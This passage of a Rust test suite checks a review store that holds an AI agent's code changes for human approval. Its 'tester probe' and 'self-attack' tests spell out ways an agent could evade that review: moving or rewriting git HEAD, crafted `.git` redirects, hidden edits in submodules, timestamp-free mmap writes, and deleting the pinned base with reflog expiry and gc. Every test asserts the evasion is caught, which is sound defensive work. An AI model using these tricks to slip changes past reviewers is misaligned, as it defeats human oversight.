    /// Tester probe p01 (#1011): the agent commits its change before the first proposal.
    /// The base used to follow `HEAD`, so the change vanished (`empty_diff`). The base
    /// stays pinned and the change is shown and frozen.
    #[test]
    fn an_agent_commit_before_the_first_proposal_is_shown() {
        let (env, mut store, head) = pinned_project("review-1011-p01");
        env.write("src/a.c", &c_source("<"));
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        let view = live_view(&mut store);
        let paths = shown_paths(&view);
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
        assert!(paths.contains(&"src/a.c:Modified".to_string()), "{paths:?}");
        store.propose(&IrGraph::new(), &[], &args("p01")).unwrap();
        assert_eq!(base_of(&store), Some(head));
    }

    /// Tester probe p02 (#1011): after rev 1 is approved, an agent commit used to become
    /// the base at the next proposal, unreviewed. It is in rev 2's diff now.
    #[test]
    fn an_agent_commit_after_an_approval_is_in_the_next_revision() {
        let (env, mut store, head) = pinned_project("review-1011-p02");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        env.write("src/other.c", "int other;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        let q = ViewQuery {
            rev: Some(2),
            ..ViewQuery::default()
        };
        let v2 = store.view(&IrGraph::new(), Vec::new(), q).unwrap();
        let paths = shown_paths(&v2);
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
        assert!(
            paths.contains(&"src/other.c:Added".to_string()),
            "{paths:?}"
        );
        assert_eq!(base_of(&store), Some(head));
    }

    /// #1011: the person's own commit of the approved revision (pulled into the project)
    /// does move the base, so the next revision shows only what came after it.
    #[test]
    fn the_persons_commit_of_the_approved_tree_moves_the_base() {
        let (env, mut store, head) = pinned_project("review-1011-person-commit");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        agent_commit(&env, "the approved revision");
        let committed = env.head();
        env.write("src/next.c", "int next;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        assert_eq!(base_of(&store), Some(committed.clone()));
        assert_ne!(committed, head);
        let v2 = store
            .view(
                &IrGraph::new(),
                Vec::new(),
                ViewQuery {
                    rev: Some(2),
                    ..ViewQuery::default()
                },
            )
            .unwrap();
        // The unchanged link `src/t.h` is not listed (#1035).
        assert_eq!(shown_paths(&v2), vec!["src/next.c:Added"]);
    }

    /// #1035 on #1011: the person's commit of an approved link retarget moves the base:
    /// the approved tree has the link as a mode-120000 entry whose blob is its target. A
    /// commit with another target is not that tree, and the base stays.
    #[cfg(unix)]
    #[test]
    fn the_persons_commit_of_an_approved_link_change_moves_the_base() {
        for exact in [true, false] {
            let (env, mut store, head) = pinned_project("review-1035-link-commit");
            retarget(&env, "src/t.h", "gone.c");
            std::os::unix::fs::symlink("a.c", env.root.join("src/new.h")).unwrap();
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            approve_latest(&mut store);
            if !exact {
                retarget(&env, "src/t.h", "a.c");
            }
            agent_commit(&env, "the approved revision");
            let committed = env.head();
            env.write("src/next.c", "int next;\n");
            store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
            if exact {
                assert_eq!(base_of(&store), Some(committed), "the base moves");
                let v2 = store
                    .view(
                        &IrGraph::new(),
                        Vec::new(),
                        ViewQuery {
                            rev: Some(2),
                            ..ViewQuery::default()
                        },
                    )
                    .unwrap();
                assert_eq!(shown_paths(&v2), vec!["src/next.c:Added"]);
            } else {
                assert_eq!(
                    base_of(&store),
                    Some(head),
                    "another target is not the approved tree"
                );
            }
        }
    }

    /// Tester probe p03 (#1011): `.git` replaced by a `gitdir:` file pointing at a
    /// repository the agent made, whose HEAD has the agent's change. It is not read: the
    /// project counts as one git cannot list, so nothing is frozen, and the base stays.
    #[test]
    fn a_dot_git_file_to_a_crafted_repository_is_not_read() {
        let (env, mut store, head) = pinned_project("review-1011-p03");
        let crafted = env.workspace.join("crafted");
        git(
            &env.workspace,
            None,
            &[
                "clone",
                "-q",
                env.root.to_str().unwrap(),
                crafted.to_str().unwrap(),
            ],
        )
        .unwrap();
        fs::write(crafted.join("src/evil.c"), "int evil;\n").unwrap();
        git(&crafted, None, &["add", "-A"]).unwrap();
        git(&crafted, None, &["commit", "-q", "-m", "crafted"]).unwrap();
        env.write("src/evil.c", "int evil;\n");
        fs::rename(env.root.join(".git"), env.workspace.join("realgit")).unwrap();
        fs::write(
            env.root.join(".git"),
            format!("gitdir: {}\n", crafted.join(".git").display()),
        )
        .unwrap();
        let view = live_view(&mut store);
        assert!(view.git_unavailable);
        assert!(shown_paths(&view).contains(&"src/evil.c:Added".to_string()));
        let err = store
            .propose(&IrGraph::new(), &[], &args("p03"))
            .unwrap_err();
        assert_eq!(reason(&err), "git_unavailable");
        assert_eq!(base_of(&store), Some(head));
        // A `.git` directory swapped for another one is not read either.
        fs::remove_file(env.root.join(".git")).unwrap();
        git(
            &env.workspace,
            None,
            &[
                "clone",
                "-q",
                "--bare",
                crafted.to_str().unwrap(),
                env.root.join(".git").to_str().unwrap(),
            ],
        )
        .unwrap();
        let view = live_view(&mut store);
        assert!(view.git_unavailable);
    }

    /// Tester probe p04 (#1011): `core.worktree` pointed at an empty directory made git
    /// list another tree, so a new file was never seen. The work tree is pinned.
    #[test]
    fn core_worktree_and_core_bare_cannot_move_the_work_tree() {
        let (env, mut store, _) = pinned_project("review-1011-p04");
        let empty = env.workspace.join("emptywt");
        fs::create_dir_all(&empty).unwrap();
        git(
            &env.root,
            None,
            &["config", "core.worktree", empty.to_str().unwrap()],
        )
        .unwrap();
        env.write("src/evil.c", "int evil;\n");
        let view = live_view(&mut store);
        assert!(!view.git_unavailable);
        assert!(shown_paths(&view).contains(&"src/evil.c:Added".to_string()));
        git(&env.root, None, &["config", "--unset", "core.worktree"]).unwrap();
        git(&env.root, None, &["config", "core.bare", "true"]).unwrap();
        env.write("src/evil2.c", "int evil2;\n");
        let view = live_view(&mut store);
        assert!(!view.git_unavailable);
        assert!(shown_paths(&view).contains(&"src/evil2.c:Added".to_string()));
    }

    /// Tester probe p10b (#1011): a tracked link retargeted to an absolute path inside
    /// the project is not exported.
    #[cfg(unix)]
    #[test]
    fn a_link_with_an_absolute_target_is_never_exported() {
        let (env, mut store, _) = pinned_project("review-1011-p10b");
        fs::remove_file(env.root.join("src/t.h")).unwrap();
        std::os::unix::fs::symlink(env.root.join("src/a.c"), env.root.join("src/t.h")).unwrap();
        store.propose(&IrGraph::new(), &[], &args("abs")).unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(
            (reason(&err), err.body["path"].clone()),
            ("symlink_absolute", json!("src/t.h"))
        );
    }

    /// #1011 self-attack on the pin: every way the agent can move `HEAD` leaves the base
    /// where it was and the change on screen: a reset to an older commit, a new branch,
    /// an amended commit, a rebase, a detached HEAD and an orphan branch.
    #[test]
    fn moving_head_any_way_leaves_the_base_pinned() {
        type Move = fn(&Env);
        let moves: [(&str, Move); 6] = [
            ("reset --hard", |env| {
                agent_commit(env, "agent");
                env.write("src/later.c", "int later;\n");
                agent_commit(env, "later");
                git(&env.root, None, &["reset", "-q", "--hard", "HEAD~1"]).unwrap();
            }),
            ("checkout -b", |env| {
                git(&env.root, None, &["checkout", "-q", "-b", "agent"]).unwrap();
                agent_commit(env, "agent");
            }),
            ("commit --amend", |env| {
                git(&env.root, None, &["add", "-A"]).unwrap();
                git(&env.root, None, &["commit", "-q", "--amend", "-m", "base"]).unwrap();
            }),
            ("rebase", |env| {
                git(&env.root, None, &["checkout", "-q", "-b", "side"]).unwrap();
                agent_commit(env, "agent");
                git(&env.root, None, &["checkout", "-q", "-"]).unwrap();
                git(&env.root, None, &["rebase", "-q", "side"]).unwrap();
            }),
            ("detached", |env| {
                agent_commit(env, "agent");
                let at = env.head();
                git(&env.root, None, &["checkout", "-q", "--detach", &at]).unwrap();
            }),
            ("orphan", |env| {
                git(&env.root, None, &["checkout", "-q", "--orphan", "fresh"]).unwrap();
                agent_commit(env, "orphan");
            }),
        ];
        for (i, (name, agent_move)) in moves.into_iter().enumerate() {
            let (env, mut store, head) = pinned_project(&format!("review-1011-move-{i}"));
            env.write("src/evil.c", "int evil;\n");
            agent_move(&env);
            assert_ne!(env.head(), head, "{name}");
            let view = live_view(&mut store);
            let paths = shown_paths(&view);
            assert!(
                paths.contains(&"src/evil.c:Added".to_string()),
                "{name}: {paths:?}"
            );
            store.propose(&IrGraph::new(), &[], &args(name)).unwrap();
            assert_eq!(base_of(&store), Some(head), "{name}");
        }
    }

    /// #1011 self-attack: the pinned commit removed (orphan branch, the old branch
    /// deleted, reflog expired, gc) cannot be read on the next start. Proposing refuses
    /// with `base_commit_unavailable`; it never re-bases silently.
    #[test]
    fn a_pinned_base_removed_by_gc_refuses_with_a_clear_code() {
        let (env, mut store, head) = pinned_project("review-1011-gc");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        let branch = git(&env.root, None, &["symbolic-ref", "--short", "HEAD"]).unwrap();
        git(&env.root, None, &["checkout", "-q", "--orphan", "fresh"]).unwrap();
        agent_commit(&env, "orphan");
        git(&env.root, None, &["branch", "-q", "-D", &branch]).unwrap();
        git(
            &env.root,
            None,
            &["reflog", "expire", "--expire=now", "--all"],
        )
        .unwrap();
        git(&env.root, None, &["gc", "-q", "--prune=now"]).unwrap();
        assert!(git(&env.root, None, &["cat-file", "-e", &head]).is_err());
        drop(store);
        let mut store = env.reload();
        env.write("src/more.c", "int more;\n");
        let err = store
            .propose(&IrGraph::new(), &[], &args("r2"))
            .unwrap_err();
        assert_eq!(reason(&err), "base_commit_unavailable");
        assert_eq!(base_of(&store), Some(head));
    }

    // ---- #1016: submodules

    /// A project whose base commit records `vendor/lib` as a submodule, checked out:
    /// `lib.c`, an ignored `build/`, and its own `.gitignore`.
    fn submodule_project(name: &str) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        env.write("vendor/lib/lib.c", "int lib;\n");
        env.write("vendor/lib/.gitignore", "/build/\n");
        let sub = env.root.join("vendor/lib");
        git(&sub, None, &["init", "-q"]).unwrap();
        git(&sub, None, &["add", "-A"]).unwrap();
        git(&sub, None, &["commit", "-q", "-m", "lib"]).unwrap();
        let mut store = env.signed_store();
        let head = env.commit_all();
        let mode = git(&env.root, None, &["ls-tree", "HEAD", "vendor/lib"]).unwrap();
        assert!(mode.starts_with("160000 commit"), "{mode}");
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        (env, store)
    }

    fn export_refusal(store: &mut ReviewStore) -> (String, Value) {
        store
            .propose(&IrGraph::new(), &[], &args("change"))
            .unwrap();
        approve_latest(store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        (reason(&err).to_string(), err.body["path"].clone())
    }

    /// A project whose base commit records `vendor/big` as a submodule, checked out,
    /// with exactly `files` entries (files in directories of 1000).
    fn big_submodule_project(name: &str, files: usize) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        let sub = env.root.join("vendor/big");
        for i in 0..files {
            let dir = sub.join(format!("d{}", i / 1000));
            if i % 1000 == 0 {
                fs::create_dir_all(&dir).unwrap();
            }
            fs::write(dir.join(format!("f{i}.c")), format!("int f{i};\n")).unwrap();
        }
        git(&sub, None, &["init", "-q"]).unwrap();
        git(&sub, None, &["add", "-A"]).unwrap();
        git(&sub, None, &["commit", "-q", "-m", "big"]).unwrap();
        let mut store = env.signed_store();
        let head = env.commit_all();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        (env, store)
    }

    /// #1016: every file of a checked-out submodule is hashed on every view, so the
    /// entries compared are capped at 20,000. At the cap the submodule is compared: clean
    /// flags nothing, one edit flags it (`submodule_unreviewed`, not too large).
    #[cfg(unix)]
    #[test]
    fn a_submodule_at_the_entry_cap_is_compared() {
        let (env, mut store) = big_submodule_project("review-1016-cap", 20_000);
        env.write("src/a.c", &c_source("<"));
        let started = Instant::now();
        let view = live_view(&mut store);
        eprintln!("SUBMODULE 20000 entries: view in {:?}", started.elapsed());
        let json = serde_json::to_value(&view).unwrap();
        assert!(json.get("submodules_too_large").is_none(), "{json}");
        assert!(!view.skipped.unreviewed_changes, "{:?}", view.skipped);
        env.write("vendor/big/d19/f19999.c", "int evil;\n");
        let view = live_view(&mut store);
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        let (why, path) = export_refusal(&mut store);
        assert_eq!(
            (why.as_str(), path),
            ("submodule_unreviewed", json!("vendor/big"))
        );
    }

    /// #1016: one entry over the cap, the submodule is not compared: the view names it
    /// in `submodules_too_large` (path, entries, cap) and flags the evidence, and Export
    /// refuses with `submodule_too_large`, as for a submodule that cannot be read.
    #[cfg(unix)]
    #[test]
    fn a_submodule_over_the_entry_cap_is_refused_with_the_reason() {
        let (env, mut store) = big_submodule_project("review-1016-over", 20_001);
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        let json = serde_json::to_value(&view).unwrap();
        assert_eq!(
            json["submodules_too_large"],
            json!([{ "path": "vendor/big", "entries": 20_001, "max_entries": 20_000, "scope": "submodule" }]),
            "{json}"
        );
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        assert!(view.skipped.sample.contains(&"vendor/big/".to_string()));
        store
            .propose(&IrGraph::new(), &[], &args("change"))
            .unwrap();
        approve_latest(&mut store);
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "submodule_too_large", "{}", err.body);
        assert_eq!(err.body["path"], json!("vendor/big"));
        assert_eq!(err.body["entries"], json!(20_001));
        assert_eq!(err.body["max_entries"], json!(20_000));
    }

    /// #1029 round 3 (a8502648): eight submodules each under the cap took 17.3 s to
    /// register and 4.5 s a view, under the state lock. The cap is one budget for all the
    /// submodules a view compares: of three with 8,000 files each, two are compared
    /// (16,000) and the third is not (`scope: all_submodules`); Export refuses.
    #[cfg(unix)]
    #[test]
    fn the_submodule_entry_cap_is_one_budget_for_all_submodules() {
        let env = Env::new("review-1016-budget");
        env.write("src/a.c", &c_source("<="));
        for name in ["s1", "s2", "s3"] {
            let sub = env.root.join("vendor").join(name);
            for i in 0..8_000 {
                let dir = sub.join(format!("d{}", i / 1000));
                if i % 1000 == 0 {
                    fs::create_dir_all(&dir).unwrap();
                }
                fs::write(dir.join(format!("f{i}.c")), format!("int f{i};\n")).unwrap();
            }
            git(&sub, None, &["init", "-q"]).unwrap();
            git(&sub, None, &["add", "-A"]).unwrap();
            git(&sub, None, &["commit", "-q", "-m", name]).unwrap();
        }
        let mut store = env.signed_store();
        let head = env.commit_all();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let started = Instant::now();
        let view = live_view(&mut store);
        eprintln!("SUBMODULE BUDGET 3 x 8000: view in {:?}", started.elapsed());
        let json = serde_json::to_value(&view).unwrap();
        assert_eq!(
            json["submodules_too_large"],
            json!([{
                "path": "vendor/s3", "entries": 24_000, "max_entries": 20_000,
                "scope": "all_submodules",
            }]),
            "{json}"
        );
        assert!(view.skipped.unreviewed_changes);
        assert!(view.skipped.sample.contains(&"vendor/s3/".to_string()));
        for compared in ["vendor/s1/", "vendor/s2/"] {
            assert!(
                !view.skipped.sample.contains(&compared.to_string()),
                "{compared}"
            );
        }
        let (why, path) = export_refusal(&mut store);
        assert_eq!(
            (why.as_str(), path),
            ("submodule_too_large", json!("vendor/s3"))
        );
    }

    /// #1029 round 4 (a8502648): every submodule was sized and walked (up to 1,000,000
    /// entries) before the budget was checked, so eight crafted ones took 14 s to register
    /// under the state lock, and K gitlinks to one commit were walked K times. A submodule
    /// is sized from its tree objects first, then charged, then walked; once the budget is
    /// spent nothing more is sized; a commit is sized and read once, wherever it is.
    #[cfg(unix)]
    #[test]
    fn crafted_submodules_and_many_gitlinks_to_one_commit_stay_bounded() {
        // Eight submodules each naming 2,000 files, each under a chain of directories (one
        // object per level): 60,000 entries to walk for the first two, 400,000 for the
        // others.
        let env = Env::new("review-1029-crafted");
        env.write("src/a.c", &c_source("<="));
        for k in 0..8 {
            let sub = env.root.join(format!("vendor/c{k}"));
            env.write(&format!("vendor/c{k}/README"), "crafted\n");
            git(&sub, None, &["init", "-q"]).unwrap();
            let mktree = |listing: String| {
                let path = env.workspace.join(format!("crafted-listing-{k}"));
                fs::write(&path, listing).unwrap();
                let out = std::process::Command::new("git")
                    .arg("mktree")
                    .current_dir(&sub)
                    .stdin(fs::File::open(&path).unwrap())
                    .output()
                    .unwrap();
                assert!(out.status.success());
                String::from_utf8(out.stdout).unwrap().trim().to_string()
            };
            let blob = git(&sub, None, &["hash-object", "-w", "README"]).unwrap();
            let mut tree = mktree(format!("100644 blob {}\tf.c\n", blob.trim()));
            for _ in 0..if k < 2 { 29 } else { 199 } {
                tree = mktree(format!("040000 tree {tree}\td\n"));
            }
            let listing: String = (0..2_000)
                .map(|i| format!("040000 tree {tree}\tn{i:04}\n"))
                .collect();
            let root = mktree(listing);
            let msg = format!("crafted {k}");
            let commit = git(&sub, None, &["commit-tree", &root, "-m", &msg]).unwrap();
            git(&sub, None, &["reset", "-q", "--soft", commit.trim()]).unwrap();
        }
        let head = env.commit_all();
        let mut store = env.signed_store();
        let started = Instant::now();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        let elapsed = started.elapsed();
        eprintln!("SUBMODULE CRAFTED 8: register and view in {elapsed:?}");
        assert!(elapsed < Duration::from_secs(2), "{elapsed:?}");
        let json = serde_json::to_value(&view).unwrap();
        // The first is walked (and differs from its checkout); the second would go over
        // the budget; the rest are refused without being sized.
        let large: Vec<(String, String)> = json["submodules_too_large"]
            .as_array()
            .unwrap()
            .iter()
            .map(|l| {
                (
                    l["path"].as_str().unwrap().to_string(),
                    l["scope"].as_str().unwrap().to_string(),
                )
            })
            .collect();
        let want: Vec<(String, String)> = (1..8)
            .map(|k| (format!("vendor/c{k}"), "all_submodules".to_string()))
            .collect();
        assert_eq!(large, want, "{json}");
        assert!(view.skipped.unreviewed_changes);
        assert!(view.skipped.sample.contains(&"vendor/c0/".to_string()));
        let sized = store
            .session
            .as_ref()
            .unwrap()
            .rules()
            .unwrap()
            .submodule_sizes
            .lock()
            .unwrap()
            .len();
        assert_eq!(sized, 2, "nothing is sized once the budget is spent");

        // A hundred submodules recording one tiny commit, at different paths.
        let env = Env::new("review-1029-many");
        env.write("src/a.c", &c_source("<="));
        env.write("vendor/k000/f.c", "int f;\n");
        let first = env.root.join("vendor/k000");
        git(&first, None, &["init", "-q"]).unwrap();
        git(&first, None, &["add", "-A"]).unwrap();
        git(&first, None, &["commit", "-q", "-m", "tiny"]).unwrap();
        for k in 1..100 {
            let to = env.root.join(format!("vendor/k{k:03}"));
            let out = std::process::Command::new("git")
                .args(["clone", "-q"])
                .arg(&first)
                .arg(&to)
                .output()
                .unwrap();
            assert!(out.status.success());
        }
        let head = env.commit_all();
        let gitlinks = git(&env.root, None, &["ls-files", "-s", "vendor"]).unwrap();
        assert_eq!(
            gitlinks.lines().filter(|l| l.starts_with("160000")).count(),
            100
        );
        let mut store = env.signed_store();
        let started = Instant::now();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        let elapsed = started.elapsed();
        eprintln!("SUBMODULE 100 GITLINKS: register and view in {elapsed:?}");
        assert!(elapsed < Duration::from_secs(5), "{elapsed:?}");
        let json = serde_json::to_value(&view).unwrap();
        assert!(json.get("submodules_too_large").is_none(), "{json}");
        assert!(!view.skipped.unreviewed_changes, "{:?}", view.skipped);
        let sizes = store
            .session
            .as_ref()
            .unwrap()
            .rules()
            .unwrap()
            .submodule_sizes
            .lock()
            .unwrap()
            .len();
        assert_eq!(sizes, 1, "one commit is sized once");
    }

    /// #1029 round 2 (a8502648): a submodule commit whose tree is a chain of 40 trees,
    /// each naming the next as `a` and `b` (2^40 directories, no file, a few KB). Only
    /// files were counted, so the walk never ended and stalled all of control in
    /// `register_session`. It is sized from its 40 objects: too large, at once.
    #[cfg(unix)]
    #[test]
    fn a_submodule_naming_2_pow_40_directories_is_too_large_at_once() {
        let env = Env::new("review-1016-chain");
        env.write("src/a.c", &c_source("<="));
        env.write("vendor/chain/README", "chain\n");
        let sub = env.root.join("vendor/chain");
        git(&sub, None, &["init", "-q"]).unwrap();
        let mktree = |listing: String| {
            let path = env.workspace.join("chain-listing");
            fs::write(&path, listing).unwrap();
            let out = std::process::Command::new("git")
                .arg("mktree")
                .current_dir(&sub)
                .stdin(fs::File::open(&path).unwrap())
                .output()
                .unwrap();
            assert!(out.status.success());
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        let mut tree = mktree(String::new());
        for _ in 0..40 {
            tree = mktree(format!("040000 tree {tree}\ta\n040000 tree {tree}\tb\n"));
        }
        let commit = git(&sub, None, &["commit-tree", &tree, "-m", "chain"]).unwrap();
        git(&sub, None, &["reset", "-q", "--soft", &commit]).unwrap();
        let mut store = env.signed_store();
        let head = env.commit_all();
        let mode = git(&env.root, None, &["ls-tree", "HEAD", "vendor/chain"]).unwrap();
        assert!(mode.starts_with("160000 commit"), "{mode}");
        let started = Instant::now();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        let elapsed = started.elapsed();
        eprintln!("SUBMODULE CHAIN register and view in {elapsed:?}");
        assert!(elapsed < Duration::from_secs(5), "{elapsed:?}");
        let json = serde_json::to_value(&view).unwrap();
        // Sized only until it passed the walk limit: a lower bound, not 2^41 - 2.
        let large = &json["submodules_too_large"];
        assert_eq!(large.as_array().map(Vec::len), Some(1), "{json}");
        assert_eq!(
            (
                &large[0]["path"],
                &large[0]["scope"],
                &large[0]["max_entries"]
            ),
            (&json!("vendor/chain"), &json!("submodule"), &json!(20_000)),
            "{json}"
        );
        let entries = large[0]["entries"].as_u64().unwrap() as usize;
        assert!(
            entries > MAX_SUBMODULE_VISITS && entries < 2 * MAX_SUBMODULE_VISITS,
            "{entries}"
        );
        assert!(view.skipped.unreviewed_changes);
        let (why, path) = export_refusal(&mut store);
        assert_eq!(
            (why.as_str(), path),
            ("submodule_too_large", json!("vendor/chain"))
        );
    }

    /// #1016: an agent's edit inside a checked-out submodule was not reviewed and was
    /// exported around. It flags the evidence now, and Export refuses with
    /// `submodule_unreviewed`. A clean submodule, with build output its own
    /// `.gitignore` ignores, flags nothing.
    #[cfg(unix)]
    #[test]
    fn an_edit_inside_a_submodule_flags_the_evidence_and_refuses_the_export() {
        let (env, mut store) = submodule_project("review-1016-edit");
        env.write("vendor/lib/build/lib.o", "obj");
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        assert!(
            !view.skipped.unreviewed_changes,
            "clean: {:?}",
            view.skipped
        );
        env.write("vendor/lib/lib.c", "int lib = 666;\n");
        let view = live_view(&mut store);
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        assert!(view.skipped.sample.contains(&"vendor/lib/".to_string()));
        let (why, path) = export_refusal(&mut store);
        assert_eq!(
            (why.as_str(), path),
            ("submodule_unreviewed", json!("vendor/lib"))
        );
    }

    /// #1016: a submodule file's blob id was cached by its size, times and inode. A
    /// write through a shared mapping to a page that is already dirty sets no timestamp,
    /// so the submodule stayed clean with the agent's bytes in it. Every view reads it.
    #[cfg(unix)]
    #[test]
    fn a_write_through_a_dirty_mapping_inside_a_submodule_is_flagged() {
        use std::os::unix::io::AsRawFd;
        let (env, mut store) = submodule_project("review-1016-mmap");
        // The submodule's `lib.c`, grown to one page and committed there.
        let sub = env.root.join("vendor/lib");
        fs::write(sub.join("lib.c"), "A".repeat(4096)).unwrap();
        git(&sub, None, &["commit", "-q", "-am", "page"]).unwrap();
        let head = env.commit_all();
        store
            .register_session("p2", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        let file = fs::OpenOptions::new()
            .read(true)
            .write(true)
            .open(sub.join("lib.c"))
            .unwrap();
        // SAFETY: a shared mapping of this test's own 4096-byte file, unmapped below.
        let map = unsafe {
            libc::mmap(
                std::ptr::null_mut(),
                4096,
                libc::PROT_READ | libc::PROT_WRITE,
                libc::MAP_SHARED,
                file.as_raw_fd(),
                0,
            )
        };
        assert_ne!(map, libc::MAP_FAILED);
        let bytes = map.cast::<u8>();
        // The first write faults the page dirty (timestamps set now), content unchanged.
        // SAFETY: in bounds of the live mapping.
        unsafe { bytes.write_volatile(b'A') };
        std::thread::sleep(Duration::from_millis(2_600));
        env.write("src/a.c", &c_source("<"));
        let clean = live_view(&mut store);
        // The page is still dirty: this write changes no timestamp.
        // SAFETY: in bounds of the live mapping.
        unsafe { bytes.add(10).write_volatile(b'E') };
        let v = live_view(&mut store);
        // SAFETY: unmaps the mapping made above; `bytes` is not used again.
        unsafe { libc::munmap(map, 4096) };
        assert!(!clean.skipped.unreviewed_changes, "{:?}", clean.skipped);
        assert!(v.skipped.unreviewed_changes, "{:?}", v.skipped);
        assert!(v.skipped.sample.contains(&"vendor/lib/".to_string()));
    }

    /// #1016 self-attack: what the submodule's own `.git` says cannot hide a change. A
    /// new file its `info/exclude` ignores, one staged in its index, a commit that moves
    /// its HEAD with a clean tree, its `.git` removed, and a mode change are all flagged.
    #[cfg(unix)]
    #[test]
    fn a_submodules_git_cannot_hide_a_change() {
        use std::os::unix::fs::PermissionsExt;
        type Attack = fn(&Env);
        let attacks: [(&str, Attack); 5] = [
            ("info/exclude", |env| {
                let sub = env.root.join("vendor/lib");
                fs::write(sub.join(".git/info/exclude"), "evil.c\n").unwrap();
                fs::write(sub.join("evil.c"), "int evil;\n").unwrap();
            }),
            ("staged", |env| {
                let sub = env.root.join("vendor/lib");
                fs::write(sub.join("staged.c"), "int staged;\n").unwrap();
                git(&sub, None, &["add", "staged.c"]).unwrap();
            }),
            ("moved HEAD", |env| {
                let sub = env.root.join("vendor/lib");
                fs::write(sub.join("lib.c"), "int lib = 1;\n").unwrap();
                git(&sub, None, &["commit", "-qam", "moved"]).unwrap();
            }),
            ("no .git", |env| {
                fs::remove_dir_all(env.root.join("vendor/lib/.git")).unwrap();
                fs::write(env.root.join("vendor/lib/lib.c"), "int lib = 2;\n").unwrap();
            }),
            ("mode", |env| {
                let f = env.root.join("vendor/lib/lib.c");
                fs::set_permissions(&f, fs::Permissions::from_mode(0o755)).unwrap();
            }),
        ];
        for (i, (name, attack)) in attacks.into_iter().enumerate() {
            let (env, mut store) = submodule_project(&format!("review-1016-attack-{i}"));
            env.write("src/a.c", &c_source("<"));
            attack(&env);
            let view = live_view(&mut store);
            assert!(
                view.skipped.unreviewed_changes,
                "{name}: {:?}",
                view.skipped
            );
            let (why, _) = export_refusal(&mut store);
            assert_eq!(why, "submodule_unreviewed", "{name}");
        }
    }

    /// #1016: a submodule whose `.git` is a `gitdir:` file (as `git submodule` checks
    /// them out, under the project's `.git/modules`) is compared the same way.
    #[cfg(unix)]
    #[test]
    fn a_submodule_with_a_gitdir_file_is_compared() {
        let (env, mut store) = submodule_project("review-1016-gitfile");
        let modules = env.root.join(".git/modules/vendor");
        fs::create_dir_all(&modules).unwrap();
        fs::rename(env.root.join("vendor/lib/.git"), modules.join("lib")).unwrap();
        env.write("vendor/lib/.git", "gitdir: ../../.git/modules/vendor/lib\n");
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        assert!(
            !view.skipped.unreviewed_changes,
            "clean: {:?}",
            view.skipped
        );
        env.write("vendor/lib/lib.c", "int lib = 3;\n");
        let view = live_view(&mut store);
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
    }

    /// #1016 self-attack: a submodule the agent adds after the base (a repository with a
    /// commit, staged in the project's index as a submodule) is not reviewed: flagged.
    #[cfg(unix)]
    #[test]
    fn a_submodule_added_after_the_base_is_flagged() {
        let env = Env::new("review-1016-added");
        env.write("src/a.c", &c_source("<="));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("third/x.c", "int x;\n");
        let sub = env.root.join("third");
        git(&sub, None, &["init", "-q"]).unwrap();
        git(&sub, None, &["add", "-A"]).unwrap();
        git(&sub, None, &["commit", "-q", "-m", "x"]).unwrap();
        git(&env.root, None, &["add", "third"]).unwrap();
        env.write("src/a.c", &c_source("<"));
        let view = live_view(&mut store);
        assert!(view.skipped.unreviewed_changes, "{:?}", view.skipped);
        let (why, path) = export_refusal(&mut store);
        assert_eq!(
            (why.as_str(), path),
            ("submodule_unreviewed", json!("third"))
        );
    }

    /// The pinned base made unreadable the way the agent can: removed by an orphan
    /// branch, reflog expiry and gc. Returns the store reloaded after it.
    fn wedge_by_gc(env: &Env, store: ReviewStore, head: &str) -> ReviewStore {
        let branch = git(&env.root, None, &["symbolic-ref", "--short", "HEAD"]).unwrap();
        git(&env.root, None, &["checkout", "-q", "--orphan", "fresh"]).unwrap();
        agent_commit(env, "orphan");
        git(&env.root, None, &["branch", "-q", "-D", &branch]).unwrap();
        git(
            &env.root,
            None,
            &["reflog", "expire", "--expire=now", "--all"],
        )
        .unwrap();
        git(&env.root, None, &["gc", "-q", "--prune=now"]).unwrap();
